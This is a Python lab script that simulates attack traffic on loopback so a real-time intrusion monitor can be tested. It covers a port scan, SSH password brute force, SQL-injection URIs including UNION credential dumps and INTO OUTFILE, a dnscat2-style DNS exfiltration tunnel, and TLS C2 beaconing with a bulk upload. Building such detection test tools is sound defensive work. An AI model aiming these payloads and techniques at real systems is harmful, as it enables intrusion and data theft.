#!/usr/bin/env python3
"""Live attack simulator for the real-time monitor (loopback lab only).

Starts throw-away local services and generates the attack traffic of the four
project cases, plus a port scan and some benign traffic, on 127.0.0.1. Run it in
a second terminal while ``monitor.py live -i lo`` is running and watch the alerts
appear on the dashboard.

  python3 tools/realtime/attack_sim.py                # all scenarios once
  python3 tools/realtime/attack_sim.py sqli dns       # chosen scenarios
  python3 tools/realtime/attack_sim.py --loop 3 --pause 10

Everything stays on loopback; no traffic leaves the machine. Ports: SSH 2222,
HTTP 8080, DNS 53531/udp, TLS 8443 (unprivileged, so no sudo is needed).
"""
import argparse
import hashlib
import http.server
import random
import socket
import socketserver
import ssl
import struct
import subprocess
import sys
import tempfile
import threading
import time
from contextlib import contextmanager
from pathlib import Path


LO = "127.0.0.1"
SCENARIOS = ["benign", "scan", "ssh", "sqli", "dns", "beacon"]


def say(msg):
    print(f"\033[96m[sim {time.strftime('%H:%M:%SZ', time.gmtime())}]\033[0m {msg}", flush=True)


# ------------------------------------------------------------------ services

@contextmanager
def sshd_service(work, port):
    """Unprivileged OpenSSH server on 127.0.0.1:port with key-only login.

    PerSourcePenalties is switched off so OpenSSH 10 does not block the lab client
    after the simulated failed logins."""
    for name in ("host_key", "client_key"):
        subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(work / name)], check=True)
    (work / "authorized_keys").write_text((work / "client_key.pub").read_text())
    cfg = work / "sshd_config"
    cfg.write_text("\n".join([
        f"HostKey {work}/host_key", f"PidFile {work}/sshd.pid", f"Port {port}", f"ListenAddress {LO}",
        "PasswordAuthentication yes", "KbdInteractiveAuthentication no", "PubkeyAuthentication yes",
        "UsePAM no", f"AuthorizedKeysFile {work}/authorized_keys", "StrictModes no",
        "PerSourcePenalties no", "MaxStartups 100", "MaxAuthTries 3", "LogLevel ERROR", ""]))
    proc = subprocess.Popen(["/usr/sbin/sshd", "-D", "-f", str(cfg)],
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(1.0)
    try:
        yield work / "client_key", port
    finally:
        proc.terminate()
        proc.wait(timeout=5)


CSV = ("id,first_name,last_name,email,phone,card_last4\n" +
       "".join(f"{i},User{i},Test{i},user{i}@example.test,555{i:04d},{4000 + i}\n" for i in range(1, 401))).encode()


class WebApp(http.server.BaseHTTPRequestHandler):
    server_version = "Apache/2.4.58 (Debian)"
    sys_version = ""

    def _send(self, code, body, ctype="text/html"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        if self.path.endswith(".csv"):
            return self._send(200, CSV, "text/csv")
        if "sqli" in self.path:
            return self._send(200, b"<html><pre>ID: 1<br>First name: admin<br>Surname: admin</pre></html>")
        return self._send(200, b"<html><h1>Intranet</h1><p>Welcome.</p></html>")

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        self.rfile.read(n)
        self.send_response(302)
        self.send_header("Location", "/index.php")
        self.send_header("Set-Cookie", "PHPSESSID=lab1234; path=/")
        self.send_header("Content-Length", "0")
        self.end_headers()

    def log_message(self, *a):
        pass


@contextmanager
def web_service(port):
    srv = http.server.ThreadingHTTPServer((LO, port), WebApp)
    th = threading.Thread(target=srv.serve_forever, daemon=True)
    th.start()
    try:
        yield
    finally:
        srv.shutdown()
        srv.server_close()


@contextmanager
def dns_service(port):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind((LO, port))
    sock.settimeout(0.3)
    stop = threading.Event()

    def loop():
        while not stop.is_set():
            try:
                data, addr = sock.recvfrom(2048)
            except socket.timeout:
                continue
            except OSError:
                break
            # echo the question back with a TXT answer
            tid = data[:2]
            q = data[12:]
            txt = hashlib.sha1(data).hexdigest().encode()
            ans = b"\xc0\x0c" + struct.pack("!HHIH", 16, 1, 30, len(txt) + 1) + bytes([len(txt)]) + txt
            sock.sendto(tid + struct.pack("!HHHHH", 0x8180, 1, 1, 0, 0) + q + ans, addr)

    th = threading.Thread(target=loop, daemon=True)
    th.start()
    try:
        yield
    finally:
        stop.set()
        sock.close()


class _TLSHandler(socketserver.BaseRequestHandler):
    def handle(self):
        try:
            with self.server.ctx.wrap_socket(self.request, server_side=True) as conn:
                conn.settimeout(5)
                total = 0
                while True:
                    chunk = conn.recv(65536)
                    if not chunk:
                        break
                    total += len(chunk)
                    if chunk.endswith(b"\n"):
                        break
                conn.sendall(b"TASK:sleep\n")
        except (OSError, ssl.SSLError):
            pass


@contextmanager
def tls_service(port, workdir, hosts=(LO,)):
    cert, key = workdir / "c2.pem", workdir / "c2.key"
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-keyout", str(key),
                    "-out", str(cert), "-days", "1", "-subj", "/CN=updates.cdn-lab.test"],
                   check=True, capture_output=True)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(cert, key)
    socketserver.ThreadingTCPServer.allow_reuse_address = True
    servers = []
    for host in hosts:
        srv = socketserver.ThreadingTCPServer((host, port), _TLSHandler)
        srv.ctx = ctx
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        servers.append(srv)
    try:
        yield
    finally:
        for srv in servers:
            srv.shutdown()
            srv.server_close()


# ------------------------------------------------------------------ scenarios

def curl(*args):
    subprocess.run(["curl", "-sS", "--max-time", "5", "-o", "/dev/null", *args],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def benign(a):
    say("benign: normal web browsing and DNS lookups")
    with web_service(a.http_port), dns_service(a.dns_port):
        for path in ("/", "/about", "/news", "/contact"):
            curl("-A", "Mozilla/5.0 (X11; Linux x86_64) Firefox/128.0", f"http://{LO}:{a.http_port}{path}")
            time.sleep(0.3)
        for name in ("www.example.com", "mail.example.com", "intranet.lab.test"):
            send_dns(a.dns_port, name, 1)
            time.sleep(0.2)


def scan(a):
    say("scan: TCP connect scan of 127.0.0.1 ports 20-60 (T1046)")
    for port in range(20, 61):
        s = socket.socket()
        s.settimeout(0.2)
        try:
            s.connect((LO, port))
        except OSError:
            pass
        finally:
            s.close()
        time.sleep(0.02)


def ssh(a):
    import paramiko
    import logging
    logging.getLogger("paramiko").setLevel(logging.CRITICAL)
    work = Path(tempfile.mkdtemp(prefix="p09-ssh-"))
    say(f"ssh: password brute force ({a.ssh_tries} tries) then key login on port {a.ssh_port} (T1110.001)")
    with sshd_service(work, a.ssh_port) as (key, port):
        for i in range(a.ssh_tries):
            c = paramiko.SSHClient()
            c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            try:
                c.connect(LO, port, username="admin", password=f"Passw0rd{i}", look_for_keys=False,
                          allow_agent=False, timeout=5, banner_timeout=5, auth_timeout=5)
            except Exception:
                pass
            finally:
                c.close()
            time.sleep(0.25)
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            import getpass
            c.connect(LO, port, username=getpass.getuser(), key_filename=str(key), look_for_keys=False,
                      allow_agent=False, timeout=6)
            for cmd in ("id", "uname -a"):
                c.exec_command(cmd)[1].read()
            say("ssh: key-based login succeeded (simulated compromise)")
        except Exception as e:
            say(f"ssh: final login failed ({e.__class__.__name__}); brute-force traffic was still generated")
        finally:
            c.close()


def sqli(a):
    base = f"http://{LO}:{a.http_port}"
    say(f"sqli: login, sqlmap-style injection, INTO OUTFILE, CSV download on {a.http_port} (T1190, T1048.003)")
    with web_service(a.http_port):
        curl("-A", "Mozilla/5.0 Firefox/128.0", "-d", "username=admin&password=password&Login=Login",
             f"{base}/login.php")
        uris = [
            "/vulnerabilities/sqli/?id=1&Submit=Submit",
            "/vulnerabilities/sqli/?id=1'&Submit=Submit",
            "/vulnerabilities/sqli/?id=1' OR '1'='1&Submit=Submit",
            "/vulnerabilities/sqli/?id=1' ORDER BY 2-- -&Submit=Submit",
            "/vulnerabilities/sqli/?id=1' ORDER BY 3-- -&Submit=Submit",
            "/vulnerabilities/sqli/?id=1' UNION SELECT 1,2-- -&Submit=Submit",
            "/vulnerabilities/sqli/?id=1' UNION SELECT table_name,2 FROM information_schema.tables-- -",
            "/vulnerabilities/sqli/?id=1' UNION SELECT user,password FROM users-- -",
            "/vulnerabilities/sqli/?id=1' UNION SELECT id,email FROM customers INTO OUTFILE "
            "'/var/www/html/dump/customers.csv'-- -",
        ]
        for u in uris:
            curl("-G", "-A", "sqlmap/1.8.4#stable (https://sqlmap.org)", "--data-urlencode",
                 "x=1", f"{base}{u.replace(' ', '%20').replace(chr(39), '%27')}")
            time.sleep(0.4)
        time.sleep(1.0)
        curl("-A", "curl/8.10", f"{base}/dump/customers.csv")


def send_dns(port, name, qtype):
    pkt = struct.pack("!HHHHHH", random.randrange(65536), 0x0100, 1, 0, 0, 0)
    for label in name.split("."):
        pkt += bytes([len(label)]) + label.encode()
    pkt += b"\x00" + struct.pack("!HH", qtype, 1)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(0.5)
    s.sendto(pkt, (LO, port))
    try:
        s.recvfrom(2048)
    except socket.timeout:
        pass
    s.close()


def dns(a):
    say(f"dns: dnscat2-shaped tunnel, {a.dns_queries} TXT/CNAME/MX queries to udp/{a.dns_port} (T1071.004)")
    secret = b"CONFIDENTIAL: Q4 payroll export " * 20
    with dns_service(a.dns_port):
        for i in range(a.dns_queries):
            chunk = secret[i * 24:(i + 1) * 24] or hashlib.sha256(bytes([i])).digest()[:24]
            hexed = (struct.pack("!HH", 0xbb73, i) + chunk).hex()
            name = f"dnscat.{hexed[:60]}.{hexed[60:] or 'ff'}.exfil-lab.test"
            send_dns(a.dns_port, name, [16, 5, 15][i % 3])
            time.sleep(0.15)


def beacon(a):
    c2a, c2b = LO, "127.0.0.2"          # two loopback "C2 servers" sharing one SNI
    say(f"beacon: {a.beacons} TLS beacons every ~{a.interval}s to {c2a} then {c2b}:{a.tls_port}, "
        "then 90 KB upload (T1071.001, T1008, T1041)")
    work = Path(tempfile.mkdtemp(prefix="p09-c2-"))
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    def one(payload, host):
        try:
            with socket.create_connection((host, a.tls_port), timeout=5) as raw:
                with ctx.wrap_socket(raw, server_hostname="updates.cdn-lab.test") as c:
                    c.sendall(payload + b"\n")
                    c.recv(64)
        except (OSError, ssl.SSLError) as e:
            say(f"beacon error: {e}")

    with tls_service(a.tls_port, work, hosts=(c2a, c2b)):
        half = a.beacons // 2
        for i in range(a.beacons):
            one(f"BEACON id=lab-implant seq={i}".encode(), c2a if i < half else c2b)
            time.sleep(a.interval * random.uniform(0.9, 1.1))
        one(b"EXFIL " + random.randbytes(90_000).hex().encode()[:90_000], c2b)


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("scenarios", nargs="*", default=[],
                    help=f"subset of {', '.join(SCENARIOS)} (default: all)")
    ap.add_argument("--loop", type=int, default=1, help="repeat the whole run N times")
    ap.add_argument("--pause", type=float, default=3.0, help="seconds between scenarios")
    ap.add_argument("--ssh-port", type=int, default=2222)
    ap.add_argument("--http-port", type=int, default=8080)
    ap.add_argument("--dns-port", type=int, default=53531)
    ap.add_argument("--tls-port", type=int, default=8443)
    ap.add_argument("--ssh-tries", type=int, default=12)
    ap.add_argument("--dns-queries", type=int, default=40)
    ap.add_argument("--beacons", type=int, default=12)
    ap.add_argument("--interval", type=float, default=2.0)
    a = ap.parse_args()
    chosen = a.scenarios or SCENARIOS
    bad = [s for s in chosen if s not in SCENARIOS]
    if bad:
        ap.error(f"unknown scenario(s) {bad}; choose from {SCENARIOS}")
    funcs = dict(benign=benign, scan=scan, ssh=ssh, sqli=sqli, dns=dns, beacon=beacon)
    for r in range(a.loop):
        for name in chosen:
            funcs[name](a)
            time.sleep(a.pause)
    say("done")


if __name__ == "__main__":
    main()
